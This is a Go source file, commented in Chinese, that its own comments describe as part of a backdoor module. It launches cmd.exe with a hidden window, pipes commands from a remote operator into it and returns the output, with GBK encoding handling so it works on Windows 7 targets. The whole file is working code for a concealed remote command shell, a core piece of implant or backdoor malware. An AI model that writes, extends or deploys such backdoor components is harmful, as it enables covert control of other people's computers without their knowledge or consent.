//go:build windows

package main

import (
	"errors"
	"fmt"
	"io"
	"os"
	"os/exec"
	"sync"
	"syscall"
	"unsafe"
)

// Windows 侧的终端 shell：隐藏窗口 + 管道承载 cmd.exe。
//
// Windows 7 没有 ConPTY，与平台内置后门同一取舍——不提供真 PTY，而是把
// cmd.exe 的 stdin/stdout 接到管道上，输入按行缓冲、转 GBK 后写入，输出按
// GBK 解回 UTF-8。这样的交互体验与平台内置后门完全一致（含退格处理与输入回显）。
type winTerminalShell struct {
	cmd    *exec.Cmd
	stdin  io.WriteCloser
	stdout *os.File
	mu     sync.Mutex
	// lineBuf 是当前尚未提交的输入行（按 rune 保存，退格删一个字符）。
	lineBuf []rune
	// echoRemain 是还没从输出里剥掉的命令回显（`命令+"\n"`）。
	//
	// cmd.exe 在 stdin 被重定向时会把收到的行回显到 stdout，且回显可能被
	// 拆到多个读块里（实机见过只回显尾部一个字符的片段）。按字节逐段剥掉
	// 已提交行，避免终端里出现「命令显示两遍」；一旦不匹配就停止剥离，
	// 绝不误吃真实输出。
	echoRemain []byte
	closed     bool
}

// newTerminalShell 拉起 Windows 终端程序（通常是 cmd.exe）。
func newTerminalShell(execPath string) (terminalShell, error) {
	cmd := exec.Command(execPath)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	// stdin 用管道；stdout+stderr 合到同一个管道（与平台一致：只读 stdout，
	// 但把 stderr 也接过来，避免错误信息丢失）。
	stdin, err := cmd.StdinPipe()
	if err != nil {
		return nil, fmt.Errorf("获取标准输入失败：%w", err)
	}
	pr, pw, err := os.Pipe()
	if err != nil {
		return nil, fmt.Errorf("创建输出管道失败：%w", err)
	}
	cmd.Stdout = pw
	cmd.Stderr = pw
	if err := cmd.Start(); err != nil {
		_ = pr.Close()
		_ = pw.Close()
		return nil, fmt.Errorf("启动终端程序失败：%w", err)
	}
	// 父进程不再需要写端：子进程退出后读端会拿到 EOF。
	_ = pw.Close()
	return &winTerminalShell{cmd: cmd, stdin: stdin, stdout: pr}, nil
}

// WriteInput 按平台口径处理操作员输入：退格删字符、回车提交整行（UTF-8 → GBK）。
func (s *winTerminalShell) WriteInput(plain string) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.closed {
		return errors.New("终端已关闭")
	}
	for _, r := range plain {
		switch {
		case r == 127: // DEL / 退格
			if len(s.lineBuf) > 0 {
				s.lineBuf = s.lineBuf[:len(s.lineBuf)-1]
			}
		case r == '\r' || r == '\n':
			if len(s.lineBuf) == 0 {
				continue
			}
			line := string(s.lineBuf)
			encoded, err := utf8ToGBK(line)
			if err != nil {
				// 编码失败丢这一行而不是把会话打死：终端不该因为中文输入挂掉。
				s.lineBuf = nil
				continue
			}
			if _, err := s.stdin.Write(append(encoded, '\n')); err != nil {
				return err
			}
			s.echoRemain = []byte(line + "\n")
			s.lineBuf = nil
		default:
			s.lineBuf = append(s.lineBuf, r)
		}
	}
	return nil
}

// Output 读一段 cmd.exe 输出（GBK → UTF-8），并去掉命令行回显。
func (s *winTerminalShell) Output() ([]byte, error) {
	buf := make([]byte, 4096)
	n, err := s.stdout.Read(buf)
	if n == 0 {
		if err == nil {
			return nil, nil
		}
		return nil, err
	}
	data, decErr := gbkToUTF8(buf[:n])
	if decErr != nil {
		// 解码失败退化为原字节（宁可显示乱码也不丢输出）。
		data = buf[:n]
	}
	return s.stripEcho(data), nil
}

// stripEcho 从输出里剥掉 cmd.exe 回显的已提交命令行。
//
// 逐字节匹配 `echoRemain`，允许回显里的 CR 被跳过（cmd 回显是 CRLF）；
// 出现不匹配立即停止并清空待剥缓冲——真实输出优先，宁可留一点重复也不能吞字节。
func (s *winTerminalShell) stripEcho(data []byte) []byte {
	s.mu.Lock()
	defer s.mu.Unlock()
	for len(s.echoRemain) > 0 && len(data) > 0 {
		want, got := s.echoRemain[0], data[0]
		switch {
		case got == want:
			s.echoRemain = s.echoRemain[1:]
			data = data[1:]
		case want == '\n' && got == '\r':
			// 回显里的 CRLF：跳过 CR，继续等 LF。
			data = data[1:]
		default:
			s.echoRemain = nil
			return data
		}
	}
	if len(s.echoRemain) == 0 {
		s.echoRemain = nil
	}
	return data
}

// EchoInput 表示由宿主回显输入（cmd.exe 在管道模式下不自己回显）。
func (s *winTerminalShell) EchoInput() bool { return true }

// SupportsResize 表示不支持窗口尺寸调整（没有真 PTY）。
func (s *winTerminalShell) SupportsResize() bool { return false }

// Resize 是空实现：管道模式没有终端窗口可调。
func (s *winTerminalShell) Resize(int, int) bool { return false }

// Close 结束 cmd.exe 并释放管道。
func (s *winTerminalShell) Close() {
	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		return
	}
	s.closed = true
	s.mu.Unlock()
	if s.cmd.Process != nil {
		_ = s.cmd.Process.Kill()
	}
	_ = s.stdin.Close()
	_ = s.stdout.Close()
	go func() { _ = s.cmd.Wait() }()
}

// 下面是用 WinAPI 做 GBK（CP936）↔ UTF-8 的转换。
//
// 为什么不用 golang.org/x/text：本后门模块必须保持 go 1.20 + 纯标准库，
// 才能在 Win7 上交叉编译（见 main.go 的模块约束）。Windows 自带代码页
// 转换，直接调 kernel32 即可，不引第三方依赖。
const cpGBK = 936

var (
	// termKernel32 与 plugin_windows.go 的 kernel32 是两个独立句柄：同一个
	// DLL 被 NewLazyDLL 两次是无害的，这里单独声明是为了让 terminal_windows.go
	// 不依赖插件加载器的符号（不同构建标签组合下也能编译）。
	termKernel32            = syscall.NewLazyDLL("kernel32.dll")
	procTermMultiByteToWide = termKernel32.NewProc("MultiByteToWideChar")
	procTermWideCharToMulti = termKernel32.NewProc("WideCharToMultiByte")
)

// gbkToUTF8 把 GBK 字节解成 UTF-8 字节。
func gbkToUTF8(data []byte) ([]byte, error) {
	if len(data) == 0 {
		return nil, nil
	}
	wide, err := multiByteToWideChar(data, cpGBK)
	if err != nil {
		return nil, err
	}
	return []byte(syscall.UTF16ToString(wide)), nil
}

// utf8ToGBK 把 UTF-8 文本编成 GBK 字节。
func utf8ToGBK(text string) ([]byte, error) {
	if text == "" {
		return nil, nil
	}
	wide, err := syscall.UTF16FromString(text)
	if err != nil {
		return nil, err
	}
	if len(wide) > 0 && wide[len(wide)-1] == 0 {
		wide = wide[:len(wide)-1]
	}
	if len(wide) == 0 {
		return nil, nil
	}
	return wideCharToMultiByte(wide, cpGBK)
}

// multiByteToWideChar 调 MultiByteToWideChar 做多字节 → UTF-16。
func multiByteToWideChar(data []byte, codePage uint32) ([]uint16, error) {
	n, _, callErr := procTermMultiByteToWide.Call(
		uintptr(codePage), 0,
		uintptr(unsafe.Pointer(&data[0])), uintptr(len(data)),
		0, 0,
	)
	if n == 0 {
		return nil, fmt.Errorf("MultiByteToWideChar 失败：%v", callErr)
	}
	out := make([]uint16, int(n))
	if r, _, callErr := procTermMultiByteToWide.Call(
		uintptr(codePage), 0,
		uintptr(unsafe.Pointer(&data[0])), uintptr(len(data)),
		uintptr(unsafe.Pointer(&out[0])), uintptr(len(out)),
	); r == 0 {
		return nil, fmt.Errorf("MultiByteToWideChar 写入失败：%v", callErr)
	}
	return out, nil
}

// wideCharToMultiByte 调 WideCharToMultiByte 做 UTF-16 → 多字节。
func wideCharToMultiByte(wide []uint16, codePage uint32) ([]byte, error) {
	n, _, callErr := procTermWideCharToMulti.Call(
		uintptr(codePage), 0,
		uintptr(unsafe.Pointer(&wide[0])), uintptr(len(wide)),
		0, 0, 0, 0,
	)
	if n == 0 {
		return nil, fmt.Errorf("WideCharToMultiByte 失败：%v", callErr)
	}
	out := make([]byte, int(n))
	if r, _, callErr := procTermWideCharToMulti.Call(
		uintptr(codePage), 0,
		uintptr(unsafe.Pointer(&wide[0])), uintptr(len(wide)),
		uintptr(unsafe.Pointer(&out[0])), uintptr(len(out)),
		0, 0,
	); r == 0 {
		return nil, fmt.Errorf("WideCharToMultiByte 写入失败：%v", callErr)
	}
	return out, nil
}
